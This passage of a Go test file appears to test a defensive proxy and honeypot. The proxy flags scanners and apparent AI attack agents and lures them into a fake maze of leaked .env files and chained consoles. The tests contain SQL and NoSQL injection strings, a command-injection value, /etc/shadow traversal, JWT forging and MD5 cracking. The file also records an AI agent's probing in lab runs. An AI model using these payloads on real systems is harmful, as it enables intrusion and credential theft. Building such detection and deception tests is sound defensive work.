// SQLite has no information_schema: the agent must find sqlite_master.
func TestSQLiteSchemaLivesInSqliteMaster(t *testing.T) {
	m := newMaze([]byte("k"), nil)
	st, _ := stackFor("node")
	m.setStack(st)
	call := injectable(t, m)
	width := 0
	for n := 1; n <= 10 && width == 0; n++ {
		if code, _ := call("x' UNION SELECT " + strings.TrimSuffix(strings.Repeat("NULL,", n), ",") + "-- -"); code == 200 {
			width = n
		}
	}
	rest := strings.Repeat(",NULL", width-1)
	if _, b := call("x' UNION SELECT group_concat(table_name)" + rest + " FROM information_schema.tables-- -"); !strings.Contains(b, "no such table: information_schema.tables") {
		t.Fatalf("information_schema on SQLite: %q", b)
	}
	_, b := call("x' UNION SELECT group_concat(name)" + rest + " FROM sqlite_master WHERE type='table'-- -")
	if !strings.Contains(b, m.tables("/api/v2/internal/orders")[0]) {
		t.Fatalf("sqlite_master should list the tables: %q", b)
	}
	if _, b = call("x' UNION SELECT group_concat(sql)" + rest + " FROM sqlite_master-- -"); !strings.Contains(b, "CREATE TABLE") {
		t.Fatalf("sqlite_master.sql should hold CREATE statements: %q", b)
	}
}

// A maze that claims Node says nothing of PHP anywhere an agent can look.
func TestNodeMazeNeverMentionsPHP(t *testing.T) {
	m := newMaze([]byte("k"), nil)
	st, _ := stackFor("node")
	m.setStack(st)
	for _, p := range []string{"/internal/portal/", "/backup/", "/backup/old/", "/backup/notes.txt", "/backup/deploy.sh", "/backup/.env", "/backup/db/users.sql",
		"/internal/portal/admin/", "/admin-legacy/", "/internal/portal/download?file=../../../../etc/shadow", "/internal/portal/view?page=../../app.js",
		"/api/v2/internal/diagnostics/ping?host=" + url.QueryEscape("127.0.0.1; id; ls; pwd")} {
		rec := httptest.NewRecorder()
		r := httptest.NewRequest("GET", p, nil)
		m.serve(rec, r, nil, payloadKind(r.URL.Path, r.URL.RawQuery, nil))
		all := strings.ToLower(rec.Body.String() + rec.Header().Get("Location") + rec.Header().Get("X-Powered-By"))
		if strings.Contains(all, "php") || strings.Contains(all, "www-data") {
			t.Errorf("%s mentions PHP: %s %q", p, rec.Header().Get("Location"), rec.Body.String())
		}
	}
}

// Behind an Express app, the maze crashes like Express.
func TestMazeClaimsTheAppsStack(t *testing.T) {
	s, _, front := setup(t)
	get(t, front.URL, "/", browser)
	if s.maze.s().Name != "node" {
		t.Fatalf("stack: %+v", *s.maze.s())
	}
	_, body := get(t, front.URL, "/.env", "sqlmap/1.8")
	if !strings.Contains(body, "NODE_ENV=production") {
		t.Fatalf("an Express app's .env: %q", body)
	}
	// Once the maze has spoken, its stack stays.
	if s.maze.adoptStack("java") {
		t.Fatal("stack changed after the maze answered")
	}
}

// RFC 6238's own test vector: SHA-1, T=59 gives 94287082, of which 287082.
func TestTOTPMatchesTheRFC(t *testing.T) {
	secret := "GEZDGNBVGY3TQOJQGEZDGNBVGY3TQOJQ" // base32 of "12345678901234567890"
	if got := totp(secret, time.Unix(59, 0)); got != "287082" {
		t.Fatalf("totp = %s, want 287082", got)
	}
}

// An agent that follows the ops chain solves five different locks, each with
// a key found behind the one before, and is never short of a next one.
func TestOpsChainCanBePlayedThrough(t *testing.T) {
	m := newMaze([]byte("k"), nil)
	now := time.Date(2026, 12, 14, 12, 0, 0, 0, time.UTC)
	m.now = func() time.Time { return now }
	jar := map[string]*http.Cookie{} // console path -> its session
	do := func(method, p string, form url.Values, bearer string) *httptest.ResponseRecorder {
		t.Helper()
		var body []byte
		if form != nil {
			body = []byte(form.Encode())
		}
		r := httptest.NewRequest(method, p, bytes.NewReader(body))
		if form != nil {
			r.Header.Set("Content-Type", "application/x-www-form-urlencoded")
		}
		if bearer != "" {
			r.Header.Set("Authorization", "Bearer "+bearer)
		}
		for path, c := range jar {
			if strings.HasPrefix(p, path) || path == "/" {
				r.AddCookie(c)
			}
		}
		rec := httptest.NewRecorder()
		m.serve(rec, r, body, payloadKind(r.URL.Path, r.URL.RawQuery, body))
		for _, c := range rec.Result().Cookies() {
			jar[cmp.Or(c.Path, "/")] = c
		}
		return rec
	}
	find := func(re, s string) []string {
		t.Helper()
		mm := regexp.MustCompile(re).FindStringSubmatch(s)
		if mm == nil {
			t.Fatalf("no %s in:\n%s", re, s)
		}
		return mm
	}
	cell := func(s string) string { return strings.TrimSuffix(strings.TrimPrefix(s, "<code>"), "</code>") }

	// The way in: the leaked admin password opens the portal.
	env := do("GET", "/backup/.env", nil, "").Body.String()
	user, pass := find(`ADMIN_DEFAULT_USER=(\S+)`, env)[1], find(`ADMIN_DEFAULT_PASSWORD=(\S+)`, env)[1]
	if rec := do("POST", "/internal/portal/login", url.Values{"username": {user}, "password": {pass}}, ""); rec.Code != 200 {
		t.Fatalf("portal login: %d", rec.Code)
	}
	page := do("GET", "/internal/portal/admin/", nil, "").Body.String()

	for n := 0; n < len(opsLocks); n++ {
		base := stagePath(n)
		if rec := do("GET", base, nil, ""); rec.Code != 200 || strings.Contains(rec.Body.String(), "Stored secrets") {
			t.Fatalf("console %d should be locked: %d", n, rec.Code)
		}
		switch lock := stageLock(n); lock {
		case "totp":
			row := find(`<td><a href="`+base+`">[^<]+</a></td><td>([^<]+)</td><td>([^<]+)</td><td>(<code>[^<]+</code>)</td>`, page)
			code := totp(cell(row[3]), now.Add(-50*time.Second)) // computed a while ago
			if rec := do("POST", base+"login", url.Values{"username": {row[1]}, "password": {row[2]}, "otp": {"000000"}}, ""); !strings.Contains(rec.Body.String(), "verification code") {
				t.Fatalf("a wrong code should be told apart: %s", rec.Body.String())
			}
			do("POST", base+"login", url.Values{"username": {row[1]}, "password": {row[2]}, "otp": {code}}, "")
		case "enc":
			file := find(`href="([^"]+\.enc)"`, page)[1]
			phrase := cell(find(`Passphrase</td><td>(<code>[^<]+</code>)`, page)[1])
			plain := opensslDecrypt(t, do("GET", file, nil, "").Body.Bytes(), phrase)
			do("POST", base+"login", url.Values{"username": {find(`username=(\S+)`, plain)[1]}, "password": {find(`password=(\S+)`, plain)[1]}}, "")
		case "jwt":
			tok := cell(find(`(<code>ey[^<]+</code>)`, page)[1])
			if rec := do("GET", base, nil, tok); rec.Code == 200 && strings.Contains(rec.Body.String(), "Stored secrets") {
				t.Fatal("the viewer token alone should not open the console")
			}
			parts := strings.Split(tok, ".")
			secret := ""
			for _, w := range weakWords { // the wordlist attack
				if hs256(w, parts[0]+"."+parts[1]) == parts[2] {
					secret = w
				}
			}
			if secret == "" {
				t.Fatal("weak secret not in the wordlist")
			}
			claims, _ := base64.RawURLEncoding.DecodeString(parts[1])
			forged := b64url(strings.Replace(string(claims), `"role":"viewer"`, `"role":"admin"`, 1))
			forged = parts[0] + "." + forged + "." + hs256(secret, parts[0]+"."+forged)
			if rec := do("GET", base, nil, forged); !strings.Contains(rec.Body.String(), "Stored secrets") {
				t.Fatalf("forged admin token should open console %d: %d %s", n, rec.Code, rec.Body.String())
			}
			do("POST", base+"login", url.Values{"token": {forged}}, "") // and a session for its files
		case "md5":
			csv := do("GET", find(`href="([^"]+-users\.csv)"`, page)[1], nil, "").Body.String()
			row := find(`\d+,([^,]+),[^,]+,([0-9a-f]{32}),admin,`, csv)
			cracked := ""
			for _, w := range weakWords {
				if md5hex(w) == row[2] {
					cracked = w
				}
			}
			do("POST", base+"login", url.Values{"username": {row[1]}, "password": {cracked}}, "")
		case "reset":
			src := do("GET", find(`href="([^"]+/src/reset\.\w+)"`, page)[1], nil, "").Body.String()
			if !strings.Contains(src, "md5") {
				t.Fatalf("reset source: %s", src)
			}
			ev := find(`password reset requested email=(\S+) console=\S+ requested_at=(\d+)`, page)
			token := md5hex(ev[1] + ":" + ev[2])
			reset := do("GET", base+"reset?email="+url.QueryEscape(ev[1])+"&token="+token, nil, "").Body.String()
			temp := cell(find(`Temporary password: (<code>[^<]+</code>)`, reset)[1])
			do("POST", base+"login", url.Values{"username": {strings.Split(ev[1], "@")[0]}, "password": {temp}}, "")
		default:
			t.Fatalf("unknown lock %q", lock)
		}
		page = do("GET", base, nil, "").Body.String()
		if !strings.Contains(page, "Stored secrets") {
			t.Fatalf("console %d (%s) did not open:\n%s", n, stageLock(n), page)
		}
	}
	// Five locks later, the next console is already waiting.
	if !strings.Contains(page, stagePath(len(opsLocks))) {
		t.Fatal("the chain should go on")
	}
}

// opsDecrypt opens an `openssl enc -aes-256-cbc -pbkdf2` file the way openssl
// does, and with openssl itself when it is installed.
func opensslDecrypt(t *testing.T, data []byte, pass string) string {
	t.Helper()
	if !bytes.HasPrefix(data, []byte("Salted__")) || len(data) < 32 {
		t.Fatalf("not an openssl file: %q", data)
	}
	kiv, _ := pbkdf2.Key(sha256.New, pass, data[8:16], 10000, 48)
	block, _ := aes.NewCipher(kiv[:32])
	ct := append([]byte(nil), data[16:]...)
	cipher.NewCBCDecrypter(block, kiv[32:]).CryptBlocks(ct, ct)
	plain := string(ct[:len(ct)-int(ct[len(ct)-1])])
	if path, err := exec.LookPath("openssl"); err == nil {
		cmd := exec.Command(path, "enc", "-d", "-aes-256-cbc", "-pbkdf2", "-k", pass)
		cmd.Stdin = bytes.NewReader(data)
		if out, err := cmd.Output(); err != nil || string(out) != plain {
			t.Fatalf("openssl disagrees: %v %q", err, out)
		}
	}
	return plain
}

// The consoles open to their puzzle only: the maze's other bugs don't work here.
func TestOpsConsolesOpenOnlyToTheirPuzzle(t *testing.T) {
	m := newMaze([]byte("k"), nil)
	post := func(p string, form url.Values, bearer string) *httptest.ResponseRecorder {
		body := []byte(form.Encode())
		r := httptest.NewRequest("POST", p, bytes.NewReader(body))
		r.Header.Set("Content-Type", "application/x-www-form-urlencoded")
		if bearer != "" {
			r.Header.Set("Authorization", "Bearer "+bearer)
		}
		rec := httptest.NewRecorder()
		m.serve(rec, r, body, payloadKind(r.URL.Path, r.URL.RawQuery, body))
		return rec
	}
	sqli := url.Values{"username": {"admin' OR '1'='1'-- -"}, "password": {"x' OR '1'='1"}, "otp": {"123456"}}
	if rec := post(stagePath(0)+"login", sqli, ""); rec.Code != 401 || len(rec.Result().Cookies()) > 0 {
		t.Fatalf("SQL injection opened a console: %d", rec.Code)
	}
	jwtStage := slices.Index(opsLocks, "jwt")
	none := b64url(`{"alg":"none","typ":"JWT"}`) + "." + b64url(`{"sub":"x","role":"admin"}`) + "."
	if rec := post(stagePath(jwtStage)+"login", url.Values{"token": {none}}, ""); rec.Code != 401 || !strings.Contains(rec.Body.String(), "algorithm not allowed") {
		t.Fatalf("alg none: %d %s", rec.Code, rec.Body.String())
	}
	if rec := post(stagePath(jwtStage)+"login", url.Values{"token": {m.viewerToken(jwtStage)}}, ""); rec.Code != 403 || !strings.Contains(rec.Body.String(), "insufficient role: viewer") {
		t.Fatalf("viewer token: %d %s", rec.Code, rec.Body.String())
	}
	// Unknown consoles are ordinary maze.
	rec := httptest.NewRecorder()
	m.serve(rec, httptest.NewRequest("GET", opsBase+"no-such-console/", nil), nil, kindNone)
	if rec.Code != 200 || !strings.Contains(rec.Body.String(), "Index of") {
		t.Fatalf("unknown console: %d", rec.Code)
	}
}

func TestOccasionalMissesNeverFlag(t *testing.T) {
	d := newDetector(6)
	now := time.Date(2026, 1, 1, 9, 0, 0, 0, time.UTC)
	d.now = func() time.Time { return now }
	// One stale bookmark, every day for two months.
	for range 60 {
		d.observe("10.0.0.1", "GET", "/old-link", "", browser, nil, nil)
		d.notFound("10.0.0.1", "/old-link", false)
		now = now.Add(24 * time.Hour)
	}
	// A whole office behind one address keeps loading the same broken image.
	for range 500 {
		d.observe("10.0.0.2", "GET", "/img/logo-2019.png", "", browser, nil, nil)
		d.notFound("10.0.0.2", "/img/logo-2019.png", false)
		now = now.Add(time.Second)
	}
	// Someone wanders through a few dead links an hour, all day.
	for i := range 100 {
		p := fmt.Sprintf("/blog/%d", i)
		d.observe("10.0.0.3", "GET", p, "", browser, nil, nil)
		d.notFound("10.0.0.3", p, false)
		now = now.Add(15 * time.Minute)
	}
	for _, c := range []string{"10.0.0.1", "10.0.0.2", "10.0.0.3"} {
		if d.isFlagged(c) {
			t.Errorf("%s flagged: %v", c, d.clients[c].Reasons)
		}
	}
	// A scanner walking a word list is still caught within a minute.
	for i := range 20 {
		p := fmt.Sprintf("/backup-%d.zip", i)
		d.observe("10.0.0.9", "GET", p, "", browser, nil, nil)
		d.notFound("10.0.0.9", p, false)
		now = now.Add(2 * time.Second)
	}
	if !d.isFlagged("10.0.0.9") {
		t.Errorf("enumeration not caught: score %d", d.clients["10.0.0.9"].Score)
	}
}

func TestProbePathsTheAppHasDontCount(t *testing.T) {
	d := newDetector(6)
	// A monitor polling the app's own Spring actuator all day.
	for range 1000 {
		d.observe("10.0.0.5", "GET", "/actuator/health", "", "Prometheus/2.53", nil, nil)
	}
	if d.isFlagged("10.0.0.5") {
		t.Fatalf("monitor flagged: %v", d.clients["10.0.0.5"].Reasons)
	}
	for _, p := range []string{"/actuator/env", "/.git/config", "/phpmyadmin"} {
		d.notFound("10.0.0.6", p, false)
	}
	if !d.isFlagged("10.0.0.6") {
		t.Fatalf("missing probe paths should count: %v", d.clients["10.0.0.6"].Reasons)
	}
}

func TestScoresFadeAndQuietClientsStartOver(t *testing.T) {
	d := newDetector(6)
	now := time.Date(2026, 1, 1, 9, 0, 0, 0, time.UTC)
	d.now = func() time.Time { return now }
	for i := range 13 { // 5 past the allowance: score 5, one short
		d.notFound("10.0.0.1", fmt.Sprintf("/x%d", i), false)
	}
	if got := d.clients["10.0.0.1"].Score; got != 5 {
		t.Fatalf("score %d, want 5", got)
	}
	now = now.Add(30 * time.Minute)
	d.observe("10.0.0.1", "GET", "/", "", browser, nil, nil)
	if got := d.clients["10.0.0.1"].Score; got != 2 {
		t.Fatalf("score after 30 quiet minutes %d, want 2", got)
	}

	d.observe("10.0.0.2", "GET", "/", "", "sqlmap/1.8", nil, nil)
	if !d.isFlagged("10.0.0.2") {
		t.Fatal("sqlmap not flagged")
	}
	now = now.Add(30 * time.Minute)
	if !d.isFlagged("10.0.0.2") {
		t.Fatal("a flag must not fade while the client is active")
	}
	now = now.Add(61 * time.Minute)
	if d.isFlagged("10.0.0.2") {
		t.Fatal("a client quiet for over an hour should start over")
	}
	if _, flagged := d.observe("10.0.0.2", "GET", "/", "", browser, nil, nil); flagged {
		t.Fatal("came back flagged after starting over")
	}
	d.Sweep()
	now = now.Add(2 * time.Hour)
	d.Sweep()
	if len(d.clients) != 0 {
		t.Fatalf("sweep kept %d quiet clients", len(d.clients))
	}
}

func TestAdminResetsAClient(t *testing.T) {
	s, _, front := setup(t)
	get(t, front.URL, "/", "sqlmap/1.8")
	if !s.det.isFlagged("127.0.0.1") {
		t.Fatal("sqlmap not flagged")
	}
	admin := httptest.NewServer(s.adminHandler())
	defer admin.Close()
	req, _ := http.NewRequest("POST", admin.URL+"/reset?client=127.0.0.1", nil)
	req.Header.Set("Origin", "https://evil.example")
	resp, _ := http.DefaultClient.Do(req)
	resp.Body.Close()
	if resp.StatusCode != 403 || !s.det.isFlagged("127.0.0.1") {
		t.Fatalf("a browser page reset a client: %d", resp.StatusCode)
	}
	resp, _ = http.Post(admin.URL+"/reset?client=127.0.0.1", "", nil)
	b, _ := io.ReadAll(resp.Body)
	resp.Body.Close()
	if !strings.Contains(string(b), `"forgotten": true`) || s.det.isFlagged("127.0.0.1") {
		t.Fatalf("reset failed: %s", b)
	}
	if code, body := get(t, front.URL, "/", browser); code != 200 || !strings.Contains(body, "app-root") {
		t.Fatalf("after reset the real app should answer: %d", code)
	}
	for _, p := range []string{"/healthz", "/readyz"} {
		resp, _ = http.Get(admin.URL + p)
		resp.Body.Close()
		if resp.StatusCode != 200 {
			t.Errorf("%s: %d", p, resp.StatusCode)
		}
	}
}

func TestTrustedProxyKeepsWhatItSaysAboutTheClient(t *testing.T) {
	for _, trust := range []bool{true, false} {
		_, app, front := setupWith(t, func(c *config) { c.trustXFF = trust })
		req, _ := http.NewRequest("GET", front.URL+"/echo", nil)
		req.Header.Set("User-Agent", browser)
		req.Header.Set("X-Forwarded-For", "203.0.113.9")
		req.Header.Set("X-Forwarded-Proto", "https")
		req.Header.Set("X-Forwarded-Host", "shop.example")
		resp, err := http.DefaultClient.Do(req)
		if err != nil {
			t.Fatal(err)
		}
		resp.Body.Close()
		h := app.hdr
		xff, proto, host := h.Get("X-Forwarded-For"), h.Get("X-Forwarded-Proto"), h.Get("X-Forwarded-Host")
		if trust && (xff != "203.0.113.9, 127.0.0.1" || proto != "https" || host != "shop.example") {
			t.Errorf("trusted proxy's headers lost: XFF %q, proto %q, host %q", xff, proto, host)
		}
		if !trust && (strings.Contains(xff, "203.0.113.9") || proto != "http" || host == "shop.example") {
			t.Errorf("untrusted client's claims passed on: XFF %q, proto %q, host %q", xff, proto, host)
		}
	}
}

func TestUntouchedAnswersKeepTheirHeaders(t *testing.T) {
	check := func(t *testing.T, front, method, p string) *http.Response {
		t.Helper()
		req, _ := http.NewRequest(method, front+p, nil)
		req.Header.Set("User-Agent", browser)
		resp, err := http.DefaultClient.Do(req)
		if err != nil {
			t.Fatal(err)
		}
		io.Copy(io.Discard, resp.Body)
		resp.Body.Close()
		return resp
	}
	_, _, front := setup(t)
	if r := check(t, front.URL, "GET", "/data.json"); r.Header.Get("Etag") != `"data-v1"` || r.Header.Get("Cache-Control") != "public, max-age=60" {
		t.Errorf("JSON answer lost its caching headers: %v", r.Header)
	}
	if r := check(t, front.URL, "HEAD", "/data.json"); r.ContentLength != int64(len(`{"items":[1,2,3]}`)) {
		t.Errorf("HEAD Content-Length %d", r.ContentLength)
	}
	if r := check(t, front.URL, "GET", "/"); r.Header.Get("Etag") != "" {
		t.Error("a baited page kept the ETag of the unbaited one")
	}
	_, _, observing := setupWith(t, func(c *config) { c.observe = true })
	if r := check(t, observing.URL, "GET", "/"); r.Header.Get("Etag") != `"home-v1"` {
		t.Errorf("observe mode changed the page's headers: %v", r.Header)
	}
}

func TestShieldCacheExpiresAndKeepsToItsBudget(t *testing.T) {
	c := newAnswerCache(10, time.Minute)
	now := time.Date(2026, 1, 1, 0, 0, 0, 0, time.UTC)
	c.now = func() time.Time { return now }
	c.put("/a", &cached{body: []byte("123456"), at: now})
	c.put("/b", &cached{body: []byte("123456"), at: now})
	if c.get("/a") == nil || c.get("/b") != nil {
		t.Fatal("budget not kept")
	}
	now = now.Add(2 * time.Minute)
	if c.get("/a") != nil {
		t.Fatal("stale answer replayed")
	}
	c.put("/b", &cached{body: []byte("123456"), at: now})
	if c.get("/b") == nil || c.bytes != 6 {
		t.Fatalf("room not reclaimed: %d bytes", c.bytes)
	}
}

func TestLogKeepsPeoplesSecretsOut(t *testing.T) {
	q := "code=4/0AbC&state=xyz&page=2&access_token=eyJ&q="
	if got := logQuery(q, kindNone, false); got != "code=***&state=***&page=2&access_token=***&q=" {
		t.Errorf("masked %q", got)
	}
	if got := logQuery("token=' OR 1=1--", kindSQLi, false); got != "token=' OR 1=1--" {
		t.Errorf("payload is evidence, keep it: %q", got)
	}
	if got := logQuery(q, kindNone, true); got != q {
		t.Errorf("flagged client's query should be kept: %q", got)
	}
}

// The SQL probes ARTEX sent in lab run 2, logged as they arrived. The first
// three reached the app before v0.4.1.
func TestLabRun2SQLProbesAreShielded(t *testing.T) {
	_, app, front := setup(t)
	get(t, front.URL, "/", "sqlmap/1.8")                // flagged
	get(t, front.URL, "/rest/products/search", browser) // known real, as /api/Products was
	for q, shield := range map[string]bool{
		"orderBy=name+||+'test'&limit=1":            true,
		"orderBy=name+FROM+Products--&limit=1":      true,
		"orderBy=name+HAVING+1=1&limit=10":          true,
		"orderBy=name%20DESC%20AND%201=1--&limit=1": true,
		"orderBy=Products.name&limit=1":             false,
	} {
		_, body := get(t, front.URL, "/rest/products/search?"+q, "curl/7.88.1")
		if shield && app.saw(q) {
			t.Errorf("%s reached the app", q)
		}
		if !shield && !app.saw(q) {
			t.Errorf("%s is no payload and should reach the app", q)
		}
		if !strings.Contains(body, "Apple Juice") {
			t.Errorf("%s: want the ordinary answer, got %q", q, body)
		}
	}
}

func TestQueryOperatorsInABody(t *testing.T) {
	if got := payloadKind("/rest/user/login", "", []byte(`{"email":{"$ne":null},"password":{"$ne":null}}`)); got != kindNoSQL {
		t.Fatalf("got %q", got)
	}
	if got := payloadKind("/rest/user/login", "", []byte("email%5B%24ne%5D=x&password%5B%24ne%5D=x")); got != kindNoSQL {
		t.Fatalf("form: got %q", got)
	}
}

// Lab run 3 (v0.4.1) tried MongoDB operators on a real endpoint after it was
// flagged, and they reached the app: v0.4.1 did not know them.
func TestLabRun3QueryOperatorsAreShielded(t *testing.T) {
	_, app, front := setup(t)
	get(t, front.URL, "/", "sqlmap/1.8")                // flagged
	get(t, front.URL, "/rest/products/search", browser) // known real, as /api/Products was
	for q, shield := range map[string]bool{
		"id[$gt]=0":        true,
		"id[$ne]=1":        true,
		"name[$regex]=.*":  true,
		"id[$exists]=true": true,
		"$where=1":         true,
		"id=1%20AND%20CAST((%27a%27%20AS%20INT))=1--": true,
		"skip=0&limit=5": false,
	} {
		_, body := get(t, front.URL, "/rest/products/search?"+q, "Python-urllib/3.11")
		if shield && app.saw(q) {
			t.Errorf("%s reached the app", q)
		}
		if !shield && !app.saw(q) {
			t.Errorf("%s is no payload and should reach the app", q)
		}
		if !strings.Contains(body, "Apple Juice") {
			t.Errorf("%s: want the ordinary answer, got %q", q, body)
		}
	}
}

// Some APIs take operators from their own pages (Strapi's filters[...][$gt]),
// so they must never flag a person, however many there are.
func TestQueryOperatorsNeverFlagPeople(t *testing.T) {
	s, app, front := setup(t)
	for i := range 40 {
		q := fmt.Sprintf("filters[price][$gt]=%d", i)
		if _, body := get(t, front.URL, "/rest/products/search?"+q, browser); !strings.Contains(body, "Apple Juice") || !app.saw(q) {
			t.Fatalf("request %d did not reach the app: %q", i, body)
		}
	}
	for c, st := range s.det.snapshot() {
		if st.Flagged || st.Score > 0 {
			t.Fatalf("%s: %+v", c, st)
		}
	}
}

// Lab run 5 spent 54 minutes in the internal API and never found the ops
// chain: nothing there led to it. Now the API itself is a way in: the spec
// names a break-glass endpoint, sessions leak a token that opens it, and what
// it returns opens the first console.
func TestTheInternalAPILeadsIntoTheOpsChain(t *testing.T) {
	m := newMaze([]byte("k"), []string{"/internal/", "/api/v2/internal/"})
	now := time.Date(2026, 12, 15, 12, 0, 0, 0, time.UTC)
	m.now = func() time.Time { return now }
	do := func(method, p, bearer string, form url.Values) *httptest.ResponseRecorder {
		t.Helper()
		var body []byte
		if form != nil {
			body = []byte(form.Encode())
		}
		r := httptest.NewRequest(method, p, bytes.NewReader(body))
		if form != nil {
			r.Header.Set("Content-Type", "application/x-www-form-urlencoded")
		}
		if bearer != "" {
			r.Header.Set("Authorization", "Bearer "+bearer)
		}
		rec := httptest.NewRecorder()
		m.serve(rec, r, body, kindNone)
		return rec
	}
	const bg = "/api/v2/internal/admin/break-glass"
	if spec := do("GET", "/api/v2/internal/openapi.json", "", nil).Body.String(); !strings.Contains(spec, bg) || !strings.Contains(spec, opsBase) {
		t.Fatalf("the spec should name %s and %s", bg, opsBase)
	}
	if rec := do("GET", bg, "", nil); rec.Code != 401 || !strings.Contains(rec.Body.String(), "Bearer") {
		t.Fatalf("break-glass without a token: %d %s", rec.Code, rec.Body.String())
	}
	var sessions struct {
		Data  []map[string]any  `json:"data"`
		Links map[string]string `json:"links"`
	}
	json.Unmarshal(do("GET", "/api/v2/internal/sessions", "", nil).Body.Bytes(), &sessions)
	if len(sessions.Data) == 0 || sessions.Links["break_glass"] != bg {
		t.Fatalf("sessions: %+v", sessions)
	}
	tok, _ := sessions.Data[3]["token"].(string)
	var key struct {
		Data []map[string]string `json:"data"`
	}
	rec := do("GET", bg, tok, nil)
	json.Unmarshal(rec.Body.Bytes(), &key)
	if rec.Code != 200 || len(key.Data) != 1 || key.Data[0]["url"] != stagePath(0) {
		t.Fatalf("break-glass with a leaked token: %d %s", rec.Code, rec.Body.String())
	}
	k := key.Data[0]
	login := do("POST", stagePath(0)+"login", "", url.Values{"username": {k["username"]}, "password": {k["password"]}, "otp": {totp(k["totp_seed"], now)}})
	var session *http.Cookie
	for _, c := range login.Result().Cookies() {
		if c.Name == "ops_session" {
			session = c
		}
	}
	if session == nil {
		t.Fatalf("the break-glass key should open %s: %d %s", stagePath(0), login.Code, login.Body.String())
	}
	r := httptest.NewRequest("GET", stagePath(0), nil)
	r.AddCookie(session)
	home := httptest.NewRecorder()
	m.serve(home, r, nil, kindNone)
	if !strings.Contains(home.Body.String(), "Stored secrets") {
		t.Fatalf("console home: %s", home.Body.String())
	}

	// The consoles' own index says where the way in is.
	idx := do("GET", opsBase, "", nil).Body.String()
	if !strings.Contains(idx, stagePath(0)) || !strings.Contains(idx, bg) || !strings.Contains(idx, "/internal/portal/admin/") {
		t.Fatalf("ops index: %s", idx)
	}
	if rec := do("GET", strings.TrimSuffix(opsBase, "/"), "", nil); rec.Code != 301 || rec.Header().Get("Location") != opsBase {
		t.Fatalf("%s without a slash: %d", opsBase, rec.Code)
	}
}

func TestRobotsPointAtTheConsoles(t *testing.T) {
	_, _, front := setup(t)
	if _, robots := get(t, front.URL, "/robots.txt", browser); !strings.Contains(robots, "Disallow: "+opsBase+"\n") {
		t.Fatalf("robots.txt:\n%s", robots)
	}
}

func TestSuccessorPaths(t *testing.T) {
	m := newMaze([]byte("k"), []string{"/internal/", "/api/v2/internal/"})
	for in, want := range map[string]string{
		"/api/Products":          "/api/v2/internal/products",
		"/api/Products/7":        "/api/v2/internal/products",
		"/rest/products/search":  "/api/v2/internal/products/search",
		"/api/v1/users/me":       "/api/v2/internal/users/me",
		"/rest/user/whoami":      "/api/v2/internal/user/whoami",
		"/api/":                  "",
		"/api/1%27%20OR%201=1--": "",
	} {
		if got := m.successor(in); got != want {
			t.Errorf("successor(%q) = %q, want %q", in, got, want)
		}
	}
	if got := newMaze([]byte("k"), []string{"/internal/"}).successor("/api/Products"); got != "" {
		t.Errorf("no API honey prefix, yet %q", got)
	}
}

// Lab runs 2 and 3 kept to the real API after they were flagged. Their answers
// now name a successor in the honey API; nobody else's do.
func TestFlaggedClientsAreShownTheSuccessor(t *testing.T) {
	_, app, front := setupWith(t, func(c *config) { c.honey = append(c.honey, "/api/v2/internal/") })
	fetch := func(p, ua string) (http.Header, string) {
		t.Helper()
		req, _ := http.NewRequest("GET", front.URL+p, nil)
		req.Header.Set("User-Agent", ua)
		resp, err := http.DefaultClient.Do(req)
		if err != nil {
			t.Fatal(err)
		}
		defer resp.Body.Close()
		b, _ := io.ReadAll(resp.Body)
		return resp.Header, string(b)
	}
	const succ = `</api/v2/internal/products/search>; rel="successor-version"`
	if h, _ := fetch("/rest/products/search", browser); h.Get("Link") != "" || h.Get("Deprecation") != "" {
		t.Fatalf("a person was shown the lure: %v", h)
	}
	fetch("/", "sqlmap/1.8") // flagged
	h, body := fetch("/rest/products/search?q=apple", "curl/8.0")
	if h.Get("Link") != succ || !strings.HasPrefix(h.Get("Deprecation"), "@") || h.Get("Sunset") == "" {
		t.Fatalf("real answer to a flagged client: %v", h)
	}
	if !strings.Contains(body, "Apple Juice") || !app.saw("q=apple") {
		t.Fatalf("the body should be the app's own: %q", body)
	}
	h, body = fetch("/rest/products/search?q=1'+UNION+SELECT+1--", "curl/8.0")
	if h.Get("Link") != succ || !strings.Contains(body, "Apple Juice") || app.saw("UNION") {
		t.Fatalf("shield answer: %v %q", h, body)
	}
}

func TestQuoteKind(t *testing.T) {
	for _, c := range []struct {
		path, query, body string
		want              string
	}{
		{"/api/Products", "id=1'", "", kindQuote},
		{"/api/Products", "id=1%27", "", kindQuote},
		{"/api/Products/1'", "", "", kindQuote},
		{"/api/Products/1%27", "", "", kindQuote},
		{"/search", "q=O'Brien", "", kindNone},
		{"/search", "q=I+don't+know", "", kindNone},
		{"/api/Products", "id=1')", "", kindQuote},
		{"/login", "", "email=admin'&password=x", kindQuote},
		{"/login", "", `{"email":"a@b.c'"}`, kindQuote},
		{"/login", "", `{"email":"a@b.c\u0027"}`, kindQuote},
		{"/search", "", `{"q":"say \"hi"}`, kindNone},
		{"/search", "", `{"q":"7\""}`, kindQuote},
		{"/search", "", `{"q":"say \"hi\""}`, kindNone},
		{"/login", "", "email=a%40b.c%27&password=x", kindQuote},
		{"/search", "q=rock+'n'+roll", "", kindNone},
		{"/search", "q=shoes", "", kindNone},
		{"/login", "", `{"email":"a@b.c","password":"x"}`, kindNone},
	} {
		if got := quoteKind(c.path, c.query, []byte(c.body)); got != c.want {
			t.Errorf("%s ? %s %s: got %q want %q", c.path, c.query, c.body, got, c.want)
		}
	}
}

// A lone quote never counts against a person (O'Brien), but from a client
// already flagged it is a probe: lab run 3's id=1' reached the app.
func TestLoneQuotesFromFlaggedClientsAreShielded(t *testing.T) {
	s, app, front := setup(t)
	if _, body := get(t, front.URL, "/rest/products/search?q=O'Brien", browser); !strings.Contains(body, "Apple Juice") || !app.saw("q=O'Brien") {
		t.Fatalf("a person's apostrophe should reach the app: %q", body)
	}
	for c, st := range s.det.snapshot() {
		if st.Score > 0 {
			t.Fatalf("%s scored for an apostrophe: %+v", c, st)
		}
	}
	get(t, front.URL, "/", "sqlmap/1.8") // flagged
	if _, body := get(t, front.URL, "/rest/products/search?id=1'", "curl/8.0"); !strings.Contains(body, "Apple Juice") || app.saw("id=1'") {
		t.Fatalf("a flagged client's lone quote reached the app: %q", body)
	}
}

// ---- review fixes ------------------------------------------------------------

func fetchWith(t *testing.T, method, u string, hdr map[string]string, body string) (*http.Response, string) {
	t.Helper()
	req, _ := http.NewRequest(method, u, strings.NewReader(body))
	for k, v := range hdr {
		req.Header.Set(k, v)
	}
	noFollow := &http.Client{CheckRedirect: func(*http.Request, []*http.Request) error { return http.ErrUseLastResponse }}
	resp, err := noFollow.Do(req)
	if err != nil {
